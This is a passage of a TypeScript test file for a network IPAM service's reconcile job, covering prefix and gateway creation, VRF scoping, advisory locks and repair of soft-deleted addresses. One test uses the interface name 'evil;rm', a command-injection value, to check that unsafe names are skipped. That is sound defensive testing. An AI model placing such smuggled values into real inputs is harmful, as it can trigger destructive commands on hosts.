          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
        ]),
      });

      await service.handleCron();

      expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('assigned-elsewhere'));
    });

    it('ensures an IPv6 zone Prefix for /64 but skips a /128 host route', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eth0', mac: 'aa:bb:cc:dd:ee:01', subnet: '2001:db8::/64', ip: '2001:db8::5' },
          { iface: 'eth1', mac: 'aa:bb:cc:dd:ee:02', subnet: '2001:db8::1/128', ip: '2001:db8::1' },
        ]),
      });

      await service.handleCron();

      const texts = getSqlTexts(tx.$executeRaw.mock.calls);
      expect(texts.filter((t: string) => t.includes('pg_advisory_xact_lock'))).toHaveLength(1);
      expect(texts.filter((t: string) => t.includes('INSERT INTO "Prefix"'))).toHaveLength(1);
    });

    it('skips a subnet with a syntactically-invalid host rather than crashing on the ::cidr cast', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eth0', mac: 'aa:bb:cc:dd:ee:01', subnet: '999.0.0.0/24', ip: '10.0.0.5' },
        ]),
      });

      await service.handleCron();

      const texts = getSqlTexts(tx.$executeRaw.mock.calls);
      expect(texts.filter((t: string) => t.includes('pg_advisory_xact_lock'))).toHaveLength(0);
      expect(texts.filter((t: string) => t.includes('INSERT INTO "Prefix"'))).toHaveLength(0);
    });
  });

  describe('prefix reconcile', () => {
    const oneNic = () =>
      buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
        ]),
      });

    const prefixInsert = (tx: { $executeRaw: { mock: { calls: unknown[][] } } }): string => {
      const inserts = getSqlTexts(tx.$executeRaw.mock.calls).filter((t) => t.includes('INSERT INTO "Prefix"'));
      expect(inserts).toHaveLength(1);
      return inserts[0];
    };

    it('guards the exact CIDR org-wide and not only in the null-VRF slot', async () => {
      const { service, tx } = oneNic();

      await service.handleCron();

      const insert = prefixInsert(tx);
      expect(insert).toContain('AND prefix = ');
      expect(insert).not.toContain('"vrfId" IS NULL');
    });

    it('still skips a subnet a prefix in its own zone already contains', async () => {
      const { service, tx } = oneNic();

      await service.handleCron();

      const insert = prefixInsert(tx);
      expect(insert).toContain('prefix >>= ');
      expect(insert).toContain('"zoneId" = ');
    });
  });

  describe('gateway reconcile', () => {
    beforeEach(() => vi.mocked(ensureIpAddress).mockClear());

    it('creates a Gateway and IpAddress from bridge presence data when prefix has no gateway', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'new-gw-ip-1' }]);

      await service.handleCron();

      expect(tx.$queryRaw).toHaveBeenCalled();
      expect(tx.gateway.create).toHaveBeenCalledWith(
        expect.objectContaining({
          data: expect.objectContaining({ prefixId: 'prefix-1', gatewayIpId: 'new-gw-ip-1', routingPriority: 100 }),
        }),
      );
      expect(tx.prefix.updateMany).toHaveBeenCalledWith(
        expect.objectContaining({
          where: { id: 'prefix-1', gatewayIpId: null },
          data: expect.objectContaining({ gatewayIpId: 'new-gw-ip-1' }),
        }),
      );
    });

    it('does not create duplicate gateway on a second run with the same data', async () => {
      const { service, tx, hgetall } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'new-gw-ip-1' }]);

      await service.handleCron();

      const gwCreateCount = tx.gateway.create.mock.calls.length;

      hgetall.mockResolvedValueOnce({
        instance_id: 'spoke-1',
        brokkr_worker_version: '1.0.1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw.mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: 'existing-ip-1', vrfId: null }]);

      await service.handleCron();

      expect(tx.gateway.create.mock.calls.length).toBe(gwCreateCount);
    });

    it('does not attempt gateway creation when no gateway field is present', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
        ]),
      });

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
    });

    it('skips auto-derived gateway entirely when prefix already has an operator-set gatewayIpId', async () => {
      const { service, tx, logger } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: 'operator-gw-ip' }]);

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();
      expect(logger.log).toHaveBeenCalledWith(expect.stringContaining('operator-set gateway'));
    });

    it('fills null gatewayIpId on prefix from bridge-derived gateway IP', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'bridge-gw-ip-1' }]);

      await service.handleCron();

      expect(tx.prefix.updateMany).toHaveBeenCalledWith(
        expect.objectContaining({
          where: { id: 'prefix-1', gatewayIpId: null },
          data: expect.objectContaining({ gatewayIpId: 'bridge-gw-ip-1' }),
        }),
      );
    });

    it('creates separate Gateway rows for multiple NICs with different subnets and gateways', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
          { iface: 'eno2', mac: 'aa:bb:cc:dd:ee:02', subnet: '10.1.0.0/24', ip: '10.1.0.5', gateway: '10.1.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-a', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'gw-ip-a' }])
        .mockResolvedValueOnce([{ id: 'prefix-b', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'gw-ip-b' }]);

      await service.handleCron();

      expect(tx.gateway.create).toHaveBeenCalledTimes(2);
      expect(tx.prefix.updateMany).toHaveBeenCalledTimes(2);
    });

    it('skips gateway derivation when the gateway address is outside the reported subnet', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.1.0.1' },
        ]),
      });

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();
    });

    it('ignores routed presence entries when deriving gateways', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          {
            iface: 'eno1',
            mac: 'aa:bb:cc:dd:ee:01',
            subnet: '10.9.0.0/16',
            ip: '10.2.0.4',
            gateway: '10.9.0.1',
            routed: true,
          },
        ]),
      });

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();
    });

    it('skips prefixes that already have a gateway row', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw.mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }]);
      tx.gateway.findFirst.mockResolvedValueOnce({ id: 'operator-gw' });

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();
    });

    it('skips the gateway when no prefix covers the reported subnet', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw.mockResolvedValueOnce([]).mockResolvedValueOnce([]);

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();

      const prefixQuery = tx.$queryRaw.mock.calls[0][0] as Prisma.Sql;
      expect(prefixQuery.sql).toContain('prefix = ');
    });

    it('materializes the exact child prefix under a supernet and binds the gateway to it', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([])
        .mockResolvedValueOnce([{ id: 'supernet-1', vrfId: 'vrf-9' }])
        .mockResolvedValueOnce([{ id: 'child-1', gatewayIpId: null, vrfId: 'vrf-9' }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'new-gw-ip' }]);

      await service.handleCron();

      const inserts = tx.$executeRaw.mock.calls.map((call) => (call[0] as Prisma.Sql).sql).join('\n');
      expect(inserts).toContain('INSERT INTO "Prefix"');
      expect(inserts).toContain('"parentId"');
      expect(inserts).toContain('IS NOT DISTINCT FROM s."vrfId"');
      expect(tx.gateway.create).toHaveBeenCalledWith(
        expect.objectContaining({
          data: expect.objectContaining({ prefixId: 'child-1', vrfId: 'vrf-9' }),
        }),
      );
      expect(tx.prefix.updateMany).toHaveBeenCalledWith(
        expect.objectContaining({ where: { id: 'child-1', gatewayIpId: null } }),
      );
    });

    it('skips a gateway whose subnet host is syntactically invalid rather than crashing on the ::cidr cast', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eth0', mac: 'aa:bb:cc:dd:ee:01', subnet: 'not-an-ip/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
      expect(tx.$queryRaw).not.toHaveBeenCalled();
    });

    it('skips a gateway whose subnet is a /32 host route', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eth0', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.1/32', ip: '10.0.0.1', gateway: '10.0.0.254' },
        ]),
      });

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
    });

    it('skips gateway from an interface with an unsafe name', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
          { iface: 'evil;rm', mac: 'aa:bb:cc:dd:ee:66', subnet: '10.1.0.0/24', ip: '10.1.0.5', gateway: '10.1.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'new-gw-ip' }]);

      await service.handleCron();

      expect(tx.gateway.create).toHaveBeenCalledTimes(1);
      expect(tx.gateway.create).toHaveBeenCalledWith(
        expect.objectContaining({
          data: expect.objectContaining({ prefixId: 'prefix-1' }),
        }),
      );
    });

    it('binds the gateway only to the exact-cidr prefix', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'specific-24', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'new-gw-ip' }]);

      await service.handleCron();

      const prefixQuery = tx.$queryRaw.mock.calls[0][0] as Prisma.Sql;
      expect(prefixQuery.sql).toContain('prefix = ');
      expect(prefixQuery.sql).not.toContain('>>=');
    });

    it('acquires an org+vrf-scoped advisory lock before gateway upserts', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'new-gw-ip' }]);

      await service.handleCron();

      const lockCalls = tx.$executeRaw.mock.calls.filter((call: unknown[]) => {
        const sql = call[0] as Prisma.Sql;
        return (
          sql.sql.includes('pg_advisory_xact_lock') &&
          (sql.values as string[]).some((v) => String(v).includes('ipam:gateway:'))
        );
      });
      expect(lockCalls).toHaveLength(1);
    });

    it('reuses any existing IpAddress row via atomic insert fallback to avoid duplicates', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([])
        .mockResolvedValueOnce([{ id: 'existing-ip' }]);

      await service.handleCron();

      expect(tx.gateway.create).toHaveBeenCalledWith(
        expect.objectContaining({ data: expect.objectContaining({ gatewayIpId: 'existing-ip' }) }),
      );
    });

    it('scopes gateway ip lookup to prefix vrf so same ip in a different vrf is not reused', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: 'vrf-zone-a' }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'new-gw-ip' }]);

      await service.handleCron();

      const insertSql = tx.$queryRaw.mock.calls[2][0] as Prisma.Sql;
      expect(insertSql.sql).toContain('IS NOT DISTINCT FROM');
      expect(insertSql.values).toContain('vrf-zone-a');

      expect(tx.gateway.create).toHaveBeenCalledWith(
        expect.objectContaining({
          data: expect.objectContaining({ vrfId: 'vrf-zone-a' }),
        }),
      );
    });

    it('creates gateway ip with null vrf when prefix has no vrf', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5', gateway: '10.0.0.1' },
        ]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: null, vrfId: null }])
        .mockResolvedValueOnce([{ gatewayIpId: null }])
        .mockResolvedValueOnce([{ id: 'new-gw-ip' }]);

      await service.handleCron();

      const insertSql = tx.$queryRaw.mock.calls[2][0] as Prisma.Sql;
      expect(insertSql.values).toContain(null);
    });

    it('does not delete or expire gateways during normal reconcile (gateways are infrastructure)', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
        ]),
      });

      await service.handleCron();

      expect(tx.gateway.create).not.toHaveBeenCalled();
      expect(tx.gateway.findFirst).not.toHaveBeenCalled();
    });

    const gatewayLive = { ...bridge100Live, gateway: '192.168.200.1' };
    const gatewayLockOrder = (tx: ReturnType<typeof buildService>['tx']) => {
      const idx = tx.$executeRaw.mock.calls.findIndex((call) =>
        call[0].values.some((value: unknown) => String(value).includes('ipam:gateway:')),
      );
      expect(idx).not.toBe(-1);
      return tx.$executeRaw.mock.invocationCallOrder[idx];
    };

    it('re-points a prefix and its gateway row from a soft-deleted address to the live duplicate, once', async () => {
      const { service, tx, hgetall, logger } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([gatewayLive]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: 'ip-dead', vrfId: null }])
        .mockResolvedValueOnce([{ id: 'ip-live' }]);
      tx.ipAddress.findMany.mockResolvedValueOnce([{ id: 'ip-dead', address: '192.168.200.1/24' }]);

      await service.handleCron();

      expect(tx.ipAddress.findMany).toHaveBeenCalledWith(
        expect.objectContaining({
          where: {
            deletedAt: { not: null },
            OR: [{ gateways: { some: { prefixId: 'prefix-1' } } }, { id: 'ip-dead' }],
          },
        }),
      );
      expect(tx.prefix.updateMany).toHaveBeenCalledWith({
        where: { id: 'prefix-1', gatewayIpId: 'ip-dead' },
        data: { gatewayIpId: 'ip-live' },
      });
      expect(tx.gateway.updateMany).toHaveBeenCalledWith({
        where: { prefixId: 'prefix-1', gatewayIpId: 'ip-dead' },
        data: { gatewayIpId: 'ip-live' },
      });
      expect(gatewayLockOrder(tx)).toBeLessThan(tx.prefix.updateMany.mock.invocationCallOrder[0]);
      expect(tx.gateway.create).not.toHaveBeenCalled();
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
      expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('prefix-1'));

      hgetall.mockResolvedValueOnce({
        instance_id: 'spoke-1',
        brokkr_worker_version: '1.0.1',
        interfaces_json: ifaceJson([gatewayLive]),
      });
      tx.$queryRaw.mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: 'ip-live', vrfId: null }]);

      await service.handleCron();

      expect(tx.prefix.updateMany).toHaveBeenCalledTimes(1);
      expect(tx.gateway.updateMany).toHaveBeenCalledTimes(1);
    });

    it('folds the live twin into the gateway row on the dead address in the same vrf instead of colliding', async () => {
      const { service, tx } = buildService({ instance_id: 'spoke-1', interfaces_json: ifaceJson([gatewayLive]) });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: 'ip-dead', vrfId: null }])
        .mockResolvedValueOnce([{ id: 'ip-live' }]);
      tx.ipAddress.findMany.mockResolvedValueOnce([{ id: 'ip-dead', address: '192.168.200.1/24' }]);
      tx.gateway.findMany.mockResolvedValueOnce([{ id: 'gw-live', vrfId: null, routingPriority: null }]);
      tx.gateway.findFirst.mockResolvedValueOnce({ id: 'gw-dead', routingPriority: 100 });

      await service.handleCron();

      expect(tx.gateway.findFirst).toHaveBeenCalledWith({
        where: { prefixId: 'prefix-1', gatewayIpId: 'ip-dead', vrfId: null },
        select: { id: true, routingPriority: true },
      });
      expect(tx.gateway.delete).toHaveBeenCalledWith({ where: { id: 'gw-live' } });
      expect(tx.gateway.delete).not.toHaveBeenCalledWith({ where: { id: 'gw-dead' } });
      expect(tx.gateway.update).toHaveBeenCalledWith({ where: { id: 'gw-dead' }, data: { routingPriority: null } });
      expect(tx.gateway.updateMany).toHaveBeenCalledWith({
        where: { prefixId: 'prefix-1', gatewayIpId: 'ip-dead' },
        data: { gatewayIpId: 'ip-live' },
      });
      expect(tx.gateway.delete.mock.invocationCallOrder[0]).toBeLessThan(
        tx.gateway.updateMany.mock.invocationCallOrder[0],
      );
    });

    it('leaves a live twin in another vrf alone and only re-points', async () => {
      const { service, tx } = buildService({ instance_id: 'spoke-1', interfaces_json: ifaceJson([gatewayLive]) });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: 'ip-dead', vrfId: null }])
        .mockResolvedValueOnce([{ id: 'ip-live' }]);
      tx.ipAddress.findMany.mockResolvedValueOnce([{ id: 'ip-dead', address: '192.168.200.1/24' }]);
      tx.gateway.findMany.mockResolvedValueOnce([{ id: 'gw-live', vrfId: 'vrf-other', routingPriority: 100 }]);
      tx.gateway.findFirst.mockResolvedValueOnce(null);

      await service.handleCron();

      expect(tx.gateway.findFirst).toHaveBeenCalledWith(
        expect.objectContaining({ where: { prefixId: 'prefix-1', gatewayIpId: 'ip-dead', vrfId: 'vrf-other' } }),
      );
      expect(tx.gateway.delete).not.toHaveBeenCalled();
      expect(tx.gateway.update).not.toHaveBeenCalled();
      expect(tx.gateway.updateMany).toHaveBeenCalledWith({
        where: { prefixId: 'prefix-1', gatewayIpId: 'ip-dead' },
        data: { gatewayIpId: 'ip-live' },
      });
    });

    it('restores a soft-deleted gateway address when no live duplicate exists', async () => {
      const { service, tx } = buildService({ instance_id: 'spoke-1', interfaces_json: ifaceJson([gatewayLive]) });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: 'ip-dead', vrfId: null }])
        .mockResolvedValueOnce([]);
      tx.ipAddress.findMany.mockResolvedValueOnce([{ id: 'ip-dead', address: '192.168.200.1' }]);

      await service.handleCron();

      expect(tx.ipAddress.updateMany).toHaveBeenCalledWith({
        where: { id: 'ip-dead' },
        data: { deletedAt: null, interfaceId: null, assignedObjectType: null, assignedObjectId: null },
      });
      expect(gatewayLockOrder(tx)).toBeLessThan(tx.ipAddress.updateMany.mock.invocationCallOrder[0]);
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();
      expect(tx.gateway.updateMany).not.toHaveBeenCalled();
      expect(tx.gateway.create).not.toHaveBeenCalled();
    });

    it('does not re-point at a live duplicate that sits in another vrf', async () => {
      const { service, tx } = buildService({ instance_id: 'spoke-1', interfaces_json: ifaceJson([gatewayLive]) });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: 'ip-dead', vrfId: 'vrf-a' }])
        .mockResolvedValueOnce([]);
      tx.ipAddress.findMany.mockResolvedValueOnce([{ id: 'ip-dead', address: '192.168.200.1/24' }]);

      await service.handleCron();

      const liveLookup = tx.$queryRaw.mock.calls[1][0];
      expect(liveLookup.sql).toContain('host(address) = host(');
      expect(liveLookup.sql).toContain('"vrfId" IS NOT DISTINCT FROM');
      expect(liveLookup.values).toContain('vrf-a');
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();
      expect(tx.gateway.updateMany).not.toHaveBeenCalled();
      expect(tx.ipAddress.updateMany).toHaveBeenCalledWith({
        where: { id: 'ip-dead' },
        data: { deletedAt: null, interfaceId: null, assignedObjectType: null, assignedObjectId: null },
      });
    });

    it('re-points a dangling vrrpVipId at the live duplicate in one tick', async () => {
      const { service, tx, hgetall } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([gatewayLive]),
      });
      tx.$queryRaw
        .mockResolvedValueOnce([{ id: 'prefix-1', gatewayIpId: 'ip-gw-live', vrrpVipId: 'ip-vip-dead', vrfId: null }])
        .mockResolvedValueOnce([{ id: 'ip-vip-live' }]);
      tx.ipAddress.findMany.mockResolvedValueOnce([{ id: 'ip-vip-dead', address: '192.168.200.250/24' }]);

      await service.handleCron();

      expect(tx.ipAddress.findMany).toHaveBeenCalledWith(
        expect.objectContaining({
          where: expect.objectContaining({ OR: expect.arrayContaining([{ id: 'ip-vip-dead' }]) }),
        }),
      );
      expect(tx.prefix.updateMany).toHaveBeenCalledTimes(1);
      expect(tx.prefix.updateMany).toHaveBeenCalledWith({
        where: { id: 'prefix-1', vrrpVipId: 'ip-vip-dead' },
        data: { vrrpVipId: 'ip-vip-live' },
      });
      expect(gatewayLockOrder(tx)).toBeLessThan(tx.prefix.updateMany.mock.invocationCallOrder[0]);
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
      expect(tx.gateway.create).not.toHaveBeenCalled();

      hgetall.mockResolvedValueOnce({
        instance_id: 'spoke-1',
        brokkr_worker_version: '1.0.1',
        interfaces_json: ifaceJson([gatewayLive]),
      });
      tx.$queryRaw.mockResolvedValueOnce([
        { id: 'prefix-1', gatewayIpId: 'ip-gw-live', vrrpVipId: 'ip-vip-live', vrfId: null },
      ]);

      await service.handleCron();

      expect(tx.prefix.updateMany).toHaveBeenCalledTimes(1);
    });
  });
});
